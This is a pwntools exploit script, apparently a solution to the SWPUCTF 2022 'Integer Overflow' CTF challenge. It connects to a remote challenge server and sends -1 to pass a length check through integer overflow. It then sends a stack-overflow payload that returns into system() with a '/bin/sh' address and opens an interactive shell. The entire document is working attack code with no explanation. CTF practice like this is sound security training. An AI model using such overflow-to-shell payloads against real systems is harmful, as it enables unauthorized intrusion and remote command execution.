from pwn import *

context(arch = 'i386', os = 'linux', log_level = 'debug')

p = remote('node5.anna.nssctf.cn', '27997')
elf = ELF(r'E:\ctf\pwn\[SWPUCTF 2022 新生赛]Integer Overflow\pwn')

backdoor = 0x080494C9
p.recvuntil(b'choice:')
p.sendline(b'1')
p.recvuntil(b' name:')
p.sendline(b'-1')
p.recvuntil(b"What's u name?")

# ret = 0x0804900e
# bin/sh 字段 0x0804a008)
payload = b'a' * (0x20 + 0x4) + p32(elf.symbols['system']) + p32(0x0804900e) + p32(0x0804a008)
p.sendline(payload)
p.interactive()